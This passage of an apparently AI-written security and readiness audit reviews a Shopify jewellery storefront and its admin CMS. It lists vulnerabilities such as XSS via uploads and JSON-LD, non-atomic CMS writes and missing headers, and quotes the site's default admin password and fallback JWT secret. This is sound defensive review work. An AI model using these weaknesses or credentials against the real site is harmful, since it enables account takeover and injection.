**Fix:** Remove `customerAccessToken` from the input schema. Inside the action, fetch it from `getCustomerAccessTokenReadOnly()` and attach internally. While here, also enforce that anonymous carts can't claim an authenticated customer.

### WR-11: `removeFromCart` Drawers `getProduct` lookup hides CMS-created products from the cart drawer

**Files:** `aneira2/components/Drawers.tsx:108-148, 211-251`

**Issue:** Cart and wishlist drawers do `const p = getProduct(line.id)` and `return null` if not found. Static seed only. A CMS-created product added to the cart renders as a blank slot. A real Shopify product not in the static seed renders as a blank slot. Wishlist drawer same issue. Customer-facing.

**Fix:** Carry product metadata on the cart line itself (set at add-time from `FEProduct`). Drop the `getProduct(line.id)` indirection entirely.

### WR-12: Admin `productEditor` doesn't allow editing the `related[]` array, doesn't allow setting `coverImage` separately from the gallery, and ignores `createdAt` race

**Files:** `aneira2/components/admin/ProductEditor.tsx:54-93`

**Issue:** Three related papercuts:

1. Edit form preserves `initial.related` verbatim — no UI to set or modify related-product references.
2. On save, `coverImage: cover[0] ?? gallery[0] ?? ''` — but the cover-image uploader is a single-image input. If the admin uploads a cover, then later removes it without re-uploading, `cover[]` becomes empty and `coverImage` silently switches to the first gallery image. Surprising.
3. On creating a new product whose `id` collides with an existing one, the save **silently overwrites the existing product** (find-existing-then-map-over-existing branch in `actions/admin.ts:117-122`). No "Product already exists, edit it instead?" guard. A merchant typing in a name that slugifies to a collision can data-loss another product.

**Fix:** Add related-handle multi-select; explicitly null-out cover if removed; reject save on slug collision with a clear error.

### WR-13: `package.json` declares `sanitize-html` but it is never imported

**Files:** `aneira2/package.json:35`

**Issue:** The dependency is shipped but no source file imports it. Either remove it (drop dependency, faster installs) or use it for CR-06 / CR-05. **Use it**, per CR-06.

### WR-14: Customer-discovery cache resets `_jwks` only via `__resetJwksCache` (test-only) — JWKS rotation requires a worker recycle if discovery TTL hits but JWKS URI is unchanged

**Files:** `aneira2/lib/auth/id-token.ts:18-23`

**Issue:** `getJwks` keys its cache on `openid.jwks_uri`. If Shopify rotates the JWKS *URI* (rare), the cache invalidates correctly. If Shopify keeps the URI stable and rotates the keys inside the JWKS (common for OIDC providers), `createRemoteJWKSet`'s internal cache handles the refresh — but only up to its default `cacheMaxAge` (10 minutes). Across a long-lived Vercel function instance, a token signed by a key rotated more than 10 minutes ago will fail validation until the worker recycles. Low risk in practice; worth documenting.

**Fix:** Pass `{ cacheMaxAge: 5 * 60 * 1000, cooldownDuration: 30 * 1000 }` to `createRemoteJWKSet`. Or leave as-is and document the failure mode.

---

## Info

### IN-01: `actions/admin.ts:55-60` `revalidatePath('/shop/[filter]', 'page')` uses Next-internal route-spec syntax

See CR-09. Listed as INFO here because CR-09 covers the deeper issue; the syntax oddity itself is just style/clarity.

### IN-02: `lib/cms/auth.ts` does not declare `import 'server-only'`

The module is consumed from server components and route handlers only, but the explicit `import 'server-only';` would defend against a future client-component import that leaks the JWT secret comparison logic into the browser bundle. Cheap mitigation.

### IN-03: `app/account/page.tsx` links to `/account/orders`, `/account/wishlist`, `/account/addresses` but none of those routes exist

Dead links. Will 404 silently on click. See "Missing for full e-commerce" below.

### IN-04: `next.config.mjs` does not allow-list `/public/uploads/*` MIME headers

Once CR-03 is addressed and uploads are restricted to images, also pin `Cache-Control` for the uploads path to a sane TTL so accidentally-replaced images don't show up stale for a week.

### IN-05: `lib/products.ts` static seed will be removed in Phase 9 per plan, but every component still consumes it

`getProduct`, `inr`, `resolveVariantId`, `COLLECTION_LABELS`, `FILTERS`, `HOME_SIGNATURE_IDS` are all exported from the static seed file. Phase 9's stated intent of deleting the seed will need a coordinated refactor of `Drawers.tsx`, `StoreProvider.tsx`, `ShopView.tsx`, `PDPView.tsx`. Track now so it doesn't become a surprise.

### IN-06: `MetalPriceBar` returns `null` when `prices.show === false`, but the layout still awaits `getMetalPrices()` on every request

Defer the read until the bar actually needs it (move to a server component imported only inside `MetalPriceBar`, or short-circuit with a static `null` until the admin enables it).

### IN-07: `app/account/page.tsx` shows `customerId.replace(/^gid:\/\/shopify\/Customer\//, '#')` to the user

UX nit — exposing the internal Shopify numeric customer ID to a customer is at best meaningless ("Signed in as customer #1234567890") and at worst a privacy-aware customer's concern. Use the customer's first name from the id_token / Customer Account API once available.

### IN-08: Logger redacts `card` / `razorpaySignature` etc. — leftover from pre-migration Razorpay, harmless

`lib/logger.ts:5-22` redacts a long list including Razorpay-specific keys. Razorpay is plan-deferred to Phase 9 teardown; the list is dead but harmless. Clean up when removing the dep.

### IN-09: `tsconfig.tsbuildinfo` mentioned in `.gitignore` but no path glob excludes `lib/shopify/generated/` from `tsc` — verify codegen output doesn't break typechecks

Lightweight verification — not a finding until proven.

---

## Missing for Full E-Commerce

These are features a complete D2C jewellery e-commerce site has but this codebase does not — listed exhaustively per the brief's instruction:

### Customer account surface
- **Order history page** (`/account/orders`) — **MISSING**. Linked from `/account` but no route exists. Customers cannot see past orders, track shipments, download invoices, or initiate returns from the site.
- **Order detail page** (`/account/orders/[id]`) — **MISSING**.
- **Address management page** (`/account/addresses`) — **MISSING**. Linked from `/account`. Customers cannot add/edit/delete shipping addresses without going to Shopify checkout each time.
- **Wishlist page** (`/account/wishlist`) — **MISSING**. The Supabase wishlist backend (`lib/wishlist.ts`) and all four wishlist server actions (`getWishlistAction`, `toggleWishlistAction`, `clearWishlistAction`, `mergeWishlistAction`) are fully built, tested, and unused. The wishlist *drawer* (`Drawers.tsx:178-254`) is the only UI surface — there's no full page, no shareable URL, no email-the-list button.
- **Profile page** (`/account/profile` or `/account/details`) — **MISSING**. No way to view/edit name, phone, email, communication preferences, marketing opt-in.
- **Password / login method management** — N/A (handled by Shopify's Customer Account flow).

### Catalogue UX
- **Search** — **MISSING**. No `/search` route, no search bar in the nav. Aneira's catalog is small now but unsearchable.
- **Filter UI beyond a single chip row** — **MISSING**. No filtering by price range, metal type (gold karat), stone (lab / mined / none), occasion (bridal / everyday), in-stock toggle.
- **Sort dropdown** — **PARTIAL**. Dropdown exists but `'newest'` and `'featured'` are no-ops (WR-02); only price-asc and price-desc work.
- **Pagination** — **MISSING**. `loadAllProducts` hardcodes `first: 100`. A catalog above 100 SKUs silently truncates.
- **Infinite scroll or load-more** — **MISSING**.
- **Recently viewed** — **MISSING**.
- **Compare products** — **MISSING**.

### Product detail page
- **Inventory display** (in-stock / low-stock / sold out / pre-order) — **MISSING**. See WR-01.
- **Quantity-restricted PDP for sold-out variants** — **MISSING**. See WR-01.
- **Notify-me / back-in-stock** — **MISSING**.
- **Size guide** — **PARTIAL**. Linked via mailto: only; no in-page size chart for rings/chains.
- **Try-on / AR preview** — N/A (out of scope).
- **Real-time price update on variant selection** — **MISSING**. Each `FEVariant` carries a `price` from Shopify, but PDPView always shows the product-level `product.price`.
- **Real-time image swap on variant selection** — **MISSING**. Many jewellery PDPs show the metal colour swap on size/karat select.

### Cart & checkout
- **Add-to-cart upsell / cross-sell** — **MISSING**.
- **Cart-level promo code** — **MISSING**.
- **Estimated delivery date** — **MISSING**.
- **Gift wrap / message** — **MISSING**.
- **Functional checkout button** — **MISSING** (CR-01).

### Trust / commerce primitives
- **Privacy Policy page** (`/privacy`) — **MISSING**.
- **Terms & Conditions** (`/terms`) — **MISSING**.
- **Returns Policy** (`/returns`) — **MISSING**.
- **Shipping Policy** (`/shipping`) — **MISSING**.
- **Refund Policy** (`/refunds`) — **MISSING**.
- **Cookie Policy** (`/cookies`) — **MISSING**.
- **Cookie consent banner / GDPR / India DPDP banner** — **MISSING**.
- **About / Contact / Press** — **PARTIAL**. The home page has the "Visit the Atelier" section but no dedicated `/contact` or `/about` page.
- **FAQ** — **MISSING**.

### SEO
- **`app/sitemap.ts`** — **MISSING**.
- **`app/robots.ts` / `public/robots.txt`** — **MISSING**.
- **`app/manifest.ts` (PWA)** — **MISSING**.
- **`favicon.ico`, apple-touch-icon, theme-color** — **MISSING** (no `public/` directory exists).
- **Open Graph & Twitter Card** metadata — **PARTIAL** (PDP has OG image; home / shop / collection pages do not).
- **`generateStaticParams` for collections** — **PRESENT** (`app/shop/[filter]/page.tsx:8-10`).
- **Canonical URLs on PDP** — **PRESENT** (`alternates.canonical`).
- **`schema.org/Product` JSON-LD** — **PRESENT** but vulnerable to XSS (CR-05) and inventory-misreporting (WR-01).
- **`schema.org/Organization` / `WebSite` site-level JSON-LD** — **MISSING**.

### Analytics & marketing
- **GA4** — **MISSING**. No `<script>` tag, no env var, no consent-gated loader.
- **PostHog** — **MISSING IMPLEMENTATION**. Env keys (`NEXT_PUBLIC_POSTHOG_KEY`, `NEXT_PUBLIC_POSTHOG_HOST`) are declared in `lib/env.ts:53-54` and never consumed.
- **Meta Pixel / TikTok Pixel** — **MISSING**.
- **Newsletter signup form** — **PARTIAL** (`DiscountModal.tsx` exists per import — not reviewed in depth — but no Resend wiring observed).
- **Email transactional templates** — **MISSING** (the `resend` dep is declared but not imported in any reviewed file).
- **WhatsApp business integration** — **PARTIAL** (floating WhatsApp button in `app/layout.tsx:57-67` links to `+919000000000` which is a placeholder).
- **Abandoned cart recovery** — N/A (Shopify-side).

### Error / loading / 404 UX
- **`app/not-found.tsx`** — **MISSING**. Branded 404 page absent.
- **`app/error.tsx`** — **MISSING**. Errors render Next's default red screen.
- **`app/global-error.tsx`** — **MISSING**. Layout-level errors crash the page entirely.
- **`app/loading.tsx`** — **MISSING**. No Suspense fallback during slow Shopify fetches.
- **Per-route `loading.tsx`** — **MISSING** for every route.
- **Per-route `error.tsx`** — **MISSING** for every route.

### Reliability
- **Sentry / observability** — **MISSING**.
- **Health check endpoint** — **MISSING**.
- **`/api/preview` for Shopify preview tokens** — **MISSING**.
- **`/api/revalidate` webhook for ad-hoc cache busts** — **MISSING**.

---

## Production-Readiness Checklist

| Item | Status | Notes |
|---|---|---|
| **Cart works end-to-end** | **FAIL** | CR-01: stub variant IDs, checkout never lights up. |
| **Add-to-cart success/error toast** | PARTIAL | StoreProvider shows a generic "added" toast; out-of-stock / rate-limited toast missing. |
| **Variant selection updates price** | FAIL | PDP uses product-level `price` always. |
| **Variant selection updates availability** | FAIL | `FEVariant.available` ignored. |
| **Variant selection updates image** | FAIL | Image gallery is product-level only. |
| **Mobile menu drawer** | PASS | `Drawers.tsx` mobile drawer present. |
| **Mobile cart drawer** | PASS (but blocked by CR-01). |
| **Mobile-responsive PDP** | UNTESTED | No mobile-specific QA observed; needs manual verification. |
| **Mobile-responsive PLP** | UNTESTED | Same. |
| **404 page branded** | FAIL | No `not-found.tsx`. |
| **500 page branded** | FAIL | No `error.tsx` / `global-error.tsx`. |
| **Loading state on slow Shopify fetch** | FAIL | No `loading.tsx`. |
| **Error boundary on RSCs** | FAIL | Same. |
| **`images.remotePatterns` allows Shopify CDN** | PASS | `cdn.shopify.com` listed. |
| **`images.remotePatterns` allows Unsplash** | PASS | listed. |
| **`Content-Security-Policy` header** | FAIL | CR-10. |
| **`X-Frame-Options` / `frame-ancestors`** | FAIL | CR-10. |
| **`X-Content-Type-Options: nosniff`** | FAIL | CR-10. |
| **`Referrer-Policy`** | FAIL | CR-10. |
| **`Strict-Transport-Security`** | FAIL | CR-10 (Vercel default may cover, not guaranteed). |
| **HSTS preload** | FAIL | Same. |
| **CSP report-uri / report-to** | FAIL | Same. |
| **CSRF protection on admin forms** | PARTIAL | Server Actions default to same-origin; not explicitly configured. CR-11. |
| **Rate limit on admin login** | FAIL | CR-02. |
| **Rate limit on cart actions** | PASS | `cartLimiter`, 30/min/IP. |
| **Rate limit on wishlist** | FAIL | No limiter on `toggleWishlistAction` etc. — should add. |
| **Rate limit on OAuth login** | PARTIAL | Limiter declared (`otpRequestLimiter` legacy name) but `/api/auth/login` doesn't call it. |
| **Admin auth: hashed password** | FAIL | CR-02 cleartext compare. |
| **Admin auth: secure JWT secret** | FAIL | CR-02 default fallback. |
| **Admin auth: env-enforced** | FAIL | CR-02 no env declaration. |
| **Iron-session sealed cookie** | PASS | Phase-2 / Phase-6 verified. |
| **PKCE on OAuth** | PASS | Phase-6 verified. |
| **OIDC nonce binding** | PASS | Phase-6-7-8 fix landed. |
| **Webhook HMAC verify (constant-time)** | PASS | Phase-2 / Phase-6-7-8 verified. |
| **Webhook idempotency (Upstash)** | PASS | Fail-open on Redis throw; in-memory fallback for dev (single-instance only). |
| **CMS data store: production-grade** | FAIL | CR-04 filesystem-bound. |
| **CMS data store: atomic writes** | FAIL | CR-04. |
| **CMS data store: concurrent write safe** | FAIL | CR-04. |
| **CMS data store: backups** | FAIL | `.data/` is gitignored, no backup mechanism. |
| **Image upload: type allowlist** | FAIL | CR-03. |
| **Image upload: size limit** | PASS | 8 MB cap. |
| **Image upload: persistent storage** | FAIL | CR-04 same root cause. |
| **Image upload: virus scan / EXIF strip** | FAIL | Not implemented. |
| **PDP JSON-LD escaped** | FAIL | CR-05. |
| **CMS HTML sanitised** | FAIL | CR-06. |
| **Input validation on admin actions** | FAIL | CR-07. |
| **Input validation on Shopify cart actions** | PASS | Zod schemas present (loose GIDs — WR-03). |
| **Input validation on wishlist actions** | PASS | Tight `PRODUCT_VARIANT_GID_RE`. |
| **`server-only` import on server modules** | PARTIAL | Most present; `lib/cms/auth.ts` and `lib/cms/types.ts` missing (IN-02). |
| **GA4 / analytics wired** | FAIL | Env keys defined, no consumer. |
| **Cookie consent / GDPR / DPDP banner** | FAIL | Missing. |
| **Privacy policy / T&C / returns / shipping pages** | FAIL | All missing. |
| **Sitemap.xml** | FAIL | No `app/sitemap.ts`. |
| **Robots.txt** | FAIL | No `app/robots.ts` / `public/robots.txt`. |
| **Canonical URLs on PDP** | PASS | `alternates.canonical` set. |
| **OG / Twitter cards on PDP** | PARTIAL | PDP only; home + collections missing. |
| **`generateStaticParams` for collections** | PASS | Listed. |
| **`generateStaticParams` for products** | PASS | Uses static seed handles. |
| **Order history page** | FAIL | Missing. |
| **Address management page** | FAIL | Missing. |
| **Wishlist page** | FAIL | Missing (backend ready). |
| **Search** | FAIL | Missing. |
| **Pagination on PLP** | FAIL | Missing (hardcoded `first: 100`). |
| **Filter sidebar** | FAIL | Single chip row only. |
| **Sort options** | PARTIAL | 2/4 actually work. |
| **Inventory UI on PDP** | FAIL | WR-01. |
| **Tests for admin actions** | FAIL | None. |
| **Tests for CMS store concurrency / atomicity** | FAIL | None. |
| **Tests for image upload validation** | FAIL | None. |
| **End-to-end cart flow test** | FAIL | None. |
| **Visual / accessibility tests** | FAIL | No Playwright / axe tests. |
| **`tsc --noEmit` clean** | PASS | Reported clean. |
| **`next build` clean** | PASS | Reported clean. |
| **Unit test count** | PASS | 113 tests passing per brief. |

---

## Admin CMS Specific Findings

The custom admin CMS layer (`lib/cms/*`, `app/admin/*`, `actions/admin.ts`, `components/admin/*`) is the highest-risk new surface. Consolidated findings — separate from the general issues above so the operator can read this section standalone:

### Authentication
- **CR-02 (Critical):** Default password `'aneira-admin'`, dev secret `'aneira-dev-admin-secret-change-me-please-32+'`, no env enforcement, no rate limit, login UI advertises the default. One chained takeover.
- **IN-02 (Info):** `lib/cms/auth.ts` missing `import 'server-only';` — defense-in-depth.
- **CR-11 (Critical):** CSRF allow-origin not explicitly configured for Server Actions.

### Authorisation / RBAC
- **No role separation.** The session is a binary "admin or not". No distinction between content editors (who can edit hero/journals/testimonials) and product managers (who can publish/delete products). All admin login = full god mode.
- **No per-action permissions.** `deleteProductAction` is gated by the same check as `saveTestimonialsAction`.
- **No two-factor.** A single password protects the entire CMS in production.
- **No password reset flow.** If the admin forgets the password, the only recovery is editing env and redeploying.

### File upload
- **CR-03 (Critical):** No MIME / extension allowlist server-side → stored XSS via SVG/HTML upload.
- **WR-05 (Warning):** No file deletion on image removal or product deletion — orphans accumulate.
- **8 MB cap is fine.** Per-IP rate limit on upload route missing — uploads could be used to fill disk in dev.

### Write atomicity / concurrency
- **CR-04 (Critical):** `fs.writeFile` is non-atomic; read-modify-write is racy; failure recovery silently returns `EMPTY_CMS` (total data loss with no signal); production filesystem is ephemeral/read-only.

### Input validation
- **CR-07 (Critical):** No Zod / runtime validation on any admin action.
- **CR-06 (Critical):** Hero and collection card HTML stored unsanitised; `sanitize-html` dep available, unused.

### Audit trail / observability
- **No edit log.** Who changed the hero title? When? Why? No audit table.
- **No version history.** No undo, no rollback, no diff.
- **No telemetry.** `revalidatePublic` runs blind; if revalidation fails, no signal.
- **No admin activity dashboard.** "Last edit was 5 minutes ago by …" — absent.

### Production-readiness
- **Cannot run on Vercel as-is** (CR-04 filesystem dependency).
- **No backup strategy** for `.data/cms.json`.
- **No migration / seed script** — moving the CMS to Supabase requires manual export/import.

### What's done correctly
- **`requireAdmin()` is called at the top of every mutating action** — the auth boundary is consistent.
- **The admin route group `app/admin/(panel)/layout.tsx` re-verifies the JWT** rather than trusting the middleware cookie-presence check (defense-in-depth, the correct pattern).
- **`/admin/login` is reachable while logged out** (correct UX) and the middleware correctly carries `returnTo`.
- **Logout deletes the cookie cleanly** and redirects to `/admin/login`.
- **The admin UI is genuinely tasteful** — no jarring departures from the brand.

---

## Notes for the Plan Author

- **The cavecrew-style brief (the user's prompt) believed `/admin/*` was middleware-rewritten to `/404`.** It is not — the middleware correctly does a cookie-presence gate + redirect to `/admin/login`. Either the brief is stale or this was changed after it was written.
- **Razorpay / NextAuth / Prisma / Cloudinary** still in `package.json` per the Phase 9 teardown plan. Logger redacts Razorpay fields no caller emits. Not actively dangerous; cleanup at Phase 9.
- The `WHATSAPP_PHONE` placeholder in `app/layout.tsx:57-67` is `+919000000000` — not a real number. Must be replaced before launch.
- The atelier address is "Adambakkam flagship" per the home page. Verify before launch.
- **Footer.tsx, Nav.tsx, DiscountModal.tsx** were not reviewed in depth in this pass (the brief was explicit about NEW + recently modified files). Recommend a focused pass on those three before launch.

---

_Reviewed: 2026-06-09_
_Reviewer: Claude (gsd-code-reviewer)_
_Depth: deep_
